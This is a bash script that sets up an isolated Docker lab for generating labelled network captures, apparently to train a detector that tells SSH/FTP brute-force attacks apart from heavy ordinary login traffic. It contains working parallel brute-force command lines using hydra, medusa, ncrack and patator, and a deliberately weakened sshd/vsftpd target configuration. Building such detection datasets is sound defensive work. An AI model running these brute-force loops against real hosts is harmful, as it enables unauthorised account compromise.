#!/usr/bin/env bash
# SPDX-License-Identifier: LicenseRef-HookProbe-HRL-1.0
# Doc 108 attack lab (v4): local login brute force vs heavy ordinary login use, for the G1 separability test.
# Runs in the doc 64 Colima VM on the Mac, on ONE internal Docker /16 network (no internet). DEVICES sit on
# 172.31.63.0/24; the TARGET on 172.31.64.10 (a different /24). A device->target flow therefore crosses a /24
# boundary — the gateway where the HookProbe box sits — so the scorer (doc 107's same-/24 drop) keeps it.
# ONE target (two targets fork-bombed the VM in capture 3). Every device hits BOTH login ports (22, 21) so each
# source yields up to two cards per 300 s window. Benign floor-clearing uses fast TCP service checks (nc), which
# clear the 1000-flow floor even while sshd's auth queue is saturated by the attack (the slow ssh "admin" device
# in capture 2 fell to 597/300 s under contention). Process fan-out is BOUNDED (spawn N, wait, repeat) so runc
# never hits EAGAIN. A capture sidecar shares the target's netns (snap length 96: IP/TCP headers only).
# Raw pcap + manifest stay in ~/.cache/hookprobe-neuro/m108. Password lists are GENERATED here; no payload text is
# committed. Labels are by construction, written to manifest.json for m108_score.py.
set -euo pipefail
L=~/.cache/hookprobe-neuro/lab
export PATH="$L/bin:$PATH" COLIMA_HOME="$L/colima-home"
export DOCKER_HOST="unix://$COLIMA_HOME/default/docker.sock"
M=~/.cache/hookprobe-neuro/m108; PCAP="$M/pcap"; mkdir -p "$PCAP" "$M/tgt"
IMG=hplab108/login
NET=m108net; SUBNET=172.31.0.0/16; TGT=172.31.64.10
DUR_ATTACK="${DUR_ATTACK:-2100}"     # seconds a tool runs per stage (>= 7 windows of 300 s)
DUR_BENIGN="${DUR_BENIGN:-4500}"     # benign runs across both attack stages
NPW="${NPW:-6000}"
APAR="${APAR:-4}"                    # parallel brute-force instances per attacker device (one target, benign fan-out
                                     # is bounded, so this is safe). Real brute forcers do a full auth per connection
                                     # (slow): 1 instance gave ~500-1000 SYN/300s in capture 4, below the floor;
                                     # APAR raises each harmful source well above 1000/300s on both ports.

say(){ printf '%s %s\n' "$(date -u +%H:%M:%S)" "$*"; }
clean(){ docker ps -aq --filter "name=m108-" | while read -r c; do docker rm -f "$c" >/dev/null 2>&1 || true; done; }
netup(){ cur=$(docker network inspect $NET --format "{{range .IPAM.Config}}{{.Subnet}}{{end}}" 2>/dev/null || true)
  if [ "$cur" != "$SUBNET" ]; then docker network rm $NET >/dev/null 2>&1 || true; docker network create --internal --subnet $SUBNET $NET >/dev/null; fi; }

mkpw(){ python3 - "$1" "$NPW" <<'PY'
import sys,random
random.seed(108)
out,n=sys.argv[1],int(sys.argv[2])
syl="ba ro ki mo lu ta ne si fa zu pe gi".split()
with open(out,"w") as f:
    for _ in range(n):
        f.write("".join(random.choice(syl) for _ in range(3))+str(random.randint(10,99))+"\n")
    f.write("labpass\n")
PY
}

target_up(){
  clean; netup
  docker run -d --name m108-tgt --network $NET --ip "$TGT" "$IMG" sh -c '
    useradd -m -s /bin/sh labuser 2>/dev/null || true; echo "labuser:labpass" | chpasswd
    mkdir -p /run/sshd /srv/ftp && chown labuser /srv/ftp
    sed -i "s/^#\?PasswordAuthentication.*/PasswordAuthentication yes/;s/^#\?PermitRootLogin.*/PermitRootLogin no/" /etc/ssh/sshd_config
    printf "MaxStartups 2000:30:5000\nMaxSessions 500\nLoginGraceTime 10\n" >> /etc/ssh/sshd_config
    printf "listen=YES\nanonymous_enable=NO\nlocal_enable=YES\nwrite_enable=YES\nseccomp_sandbox=NO\nallow_writeable_chroot=YES\nmax_clients=0\nmax_per_ip=0\npasv_min_port=30000\npasv_max_port=30400\n" > /etc/vsftpd.conf
    /usr/sbin/sshd
    /usr/sbin/vsftpd /etc/vsftpd.conf &
    exec tail -f /dev/null' >/dev/null
  sleep 5
  docker run -d --name m108-cap --network "container:m108-tgt" -v "$PCAP:/cap" "$IMG" \
    tcpdump -i eth0 -s96 -U -w "/cap/run1.pcap" 'tcp port 22 or tcp port 21' >/dev/null
  sleep 2
}
stopcap(){ docker stop m108-cap >/dev/null 2>&1 || true; }

# --- harmful: real brute force on both ports, bounded (2 procs/device), tool-internal threading does the volume
dev_hydra(){ docker run -d --name "m108-$2" --network $NET --ip "$1" -v "$M/tgt:/w" "$IMG" sh -c "
  end=\$((\$(date +%s)+$DUR_ATTACK)); while [ \$(date +%s) -lt \$end ]; do for j in \$(seq $APAR); do
    hydra -l labuser -P /w/pw.txt -t 32 -o /dev/null $TGT ssh >/dev/null 2>&1 &
    hydra -l labuser -P /w/pw.txt -t 32 -o /dev/null $TGT ftp >/dev/null 2>&1 & done; wait; done" >/dev/null; }
dev_medusa(){ docker run -d --name "m108-$2" --network $NET --ip "$1" -v "$M/tgt:/w" "$IMG" sh -c "
  end=\$((\$(date +%s)+$DUR_ATTACK)); while [ \$(date +%s) -lt \$end ]; do for j in \$(seq $APAR); do
    medusa -h $TGT -u labuser -P /w/pw.txt -M ssh -t 16 >/dev/null 2>&1 &
    medusa -h $TGT -u labuser -P /w/pw.txt -M ftp -t 16 >/dev/null 2>&1 & done; wait; done" >/dev/null; }
# stage-2 attackers are created at the START but SLEEP through stage 1, then run for DUR_ATTACK — so no
# container is created mid-run (the stage-1->2 transition spike crashed runc in captures 3 and 5).
dev_ncrack(){ docker run -d --name "m108-$2" --network $NET --ip "$1" -v "$M/tgt:/w" "$IMG" sh -c "
  sleep $DUR_ATTACK; end=\$((\$(date +%s)+$DUR_ATTACK)); while [ \$(date +%s) -lt \$end ]; do for j in \$(seq $APAR); do
    ncrack --connection-limit 100 -g cl=60,cr=0 -u labuser -P /w/pw.txt $TGT:22 >/dev/null 2>&1 &
    ncrack --connection-limit 100 -g cl=60,cr=0 -u labuser -P /w/pw.txt $TGT:21 >/dev/null 2>&1 & done; wait; done" >/dev/null; }
dev_patator(){ docker run -d --name "m108-$2" --network $NET --ip "$1" -v "$M/tgt:/w" "$IMG" sh -c "
  sleep $DUR_ATTACK; end=\$((\$(date +%s)+$DUR_ATTACK)); while [ \$(date +%s) -lt \$end ]; do for j in \$(seq $APAR); do
    patator ssh_login host=$TGT user=labuser password=FILE0 0=/w/pw.txt -t 16 -x ignore:fgrep=failed >/dev/null 2>&1 &
    patator ftp_login host=$TGT user=labuser password=FILE0 0=/w/pw.txt -t 16 -x ignore:fgrep=denied >/dev/null 2>&1 & done; wait; done" >/dev/null; }

# --- harmless, bounded fan-out (spawn N, wait, repeat). nc service checks clear the floor under contention.
dev_monitor(){ docker run -d --name "m108-$2" --network $NET --ip "$1" "$IMG" sh -c "
  end=\$((\$(date +%s)+$DUR_BENIGN)); while [ \$(date +%s) -lt \$end ]; do
    for i in \$(seq 8); do nc -w1 $TGT 22 </dev/null >/dev/null 2>&1 & nc -w1 $TGT 21 </dev/null >/dev/null 2>&1 & done; wait; done" >/dev/null; }
dev_health(){ docker run -d --name "m108-$2" --network $NET --ip "$1" "$IMG" sh -c "
  end=\$((\$(date +%s)+$DUR_BENIGN)); while [ \$(date +%s) -lt \$end ]; do
    for i in \$(seq 8); do (printf 'SSH-2.0-healthcheck\r\n'; sleep 0.2) | nc -w1 $TGT 22 >/dev/null 2>&1 & nc -w1 $TGT 21 </dev/null >/dev/null 2>&1 & done; wait; done" >/dev/null; }
dev_backup(){ docker run -d --name "m108-$2" --network $NET --ip "$1" "$IMG" sh -c "
  head -c 2000000 /dev/urandom > /tmp/f.bin
  end=\$((\$(date +%s)+$DUR_BENIGN)); while [ \$(date +%s) -lt \$end ]; do
    for i in \$(seq 10); do sshpass -p labpass sftp -o StrictHostKeyChecking=no labuser@$TGT >/dev/null 2>&1 <<SFTP &
put /tmp/f.bin r\$i.bin
SFTP
      nc -w1 $TGT 21 </dev/null >/dev/null 2>&1 & done; wait; done" >/dev/null; }
dev_poll(){ docker run -d --name "m108-$2" --network $NET --ip "$1" "$IMG" sh -c "
  end=\$((\$(date +%s)+$DUR_BENIGN)); while [ \$(date +%s) -lt \$end ]; do
    sshpass -p labpass ssh -o StrictHostKeyChecking=no -o ConnectTimeout=5 labuser@$TGT true >/dev/null 2>&1 || true
    sleep 1; done" >/dev/null; }

run(){
  target_up; mkpw "$M/tgt/pw.txt"
  say "benign devices (both stages) up"
  dev_health 172.31.63.101 b-health1; dev_monitor 172.31.63.102 b-monitor1
  dev_backup 172.31.63.103 b-backup1; dev_poll   172.31.63.104 b-poll1
  dev_health 172.31.63.111 b-health2; dev_monitor 172.31.63.112 b-monitor2
  dev_backup 172.31.63.113 b-backup2; dev_poll   172.31.63.114 b-poll2
  # all attackers created now (cold VM); stage-1 run 0..DUR, stage-2 sleep DUR then run DUR. No mid-run docker ops.
  say "stage 1 harmful (active now): hydra x2, medusa x2"
  dev_hydra 172.31.63.21 a-hydra1; sleep 2; dev_hydra 172.31.63.22 a-hydra2; sleep 2
  dev_medusa 172.31.63.23 a-medusa1; sleep 2; dev_medusa 172.31.63.24 a-medusa2; sleep 2
  say "stage 2 harmful (created idle, wake at +${DUR_ATTACK}s): ncrack x2, patator x2"
  dev_ncrack 172.31.63.31 a-ncrack1; sleep 2; dev_ncrack 172.31.63.32 a-ncrack2; sleep 2
  dev_patator 172.31.63.33 a-patator1; sleep 2; dev_patator 172.31.63.34 a-patator2
  say "running both stages (~$((DUR_ATTACK*2/60)) min)"
  sleep "$((DUR_ATTACK*2 + 90))"
  say "stopping"
  for n in $(docker ps -aq --filter 'name=m108-a-' --filter 'name=m108-b-'); do docker rm -f "$n" >/dev/null 2>&1 || true; done
  stopcap
  python3 - > "$M/pcap/manifest.json" <<'PY'
import json
dev={}
def put(ip,harmful,stage,kind): dev["172.31.63.%d"%ip]={"harmful":harmful,"stage":stage,"kind":kind}
put(21,True,1,"hydra"); put(22,True,1,"hydra"); put(23,True,1,"medusa"); put(24,True,1,"medusa")
put(31,True,2,"ncrack"); put(32,True,2,"ncrack"); put(33,True,2,"patator"); put(34,True,2,"patator")
for s,base in ((1,100),(2,110)):
    put(base+1,False,s,"health"); put(base+2,False,s,"monitor")
    put(base+3,False,s,"backup"); put(base+4,False,s,"poll")
json.dump({"captures":["run1.pcap"],"devices":dev},open("/dev/stdout","w"),indent=1)
PY
  docker rm -f m108-tgt >/dev/null 2>&1 || true
  say "manifest written; pcap run1.pcap in $PCAP"
}

case "${1:-run}" in
  run) run ;;
  clean) clean; docker network rm $NET >/dev/null 2>&1 || true ;;
  *) echo "usage: $0 [run|clean]"; exit 2 ;;
esac
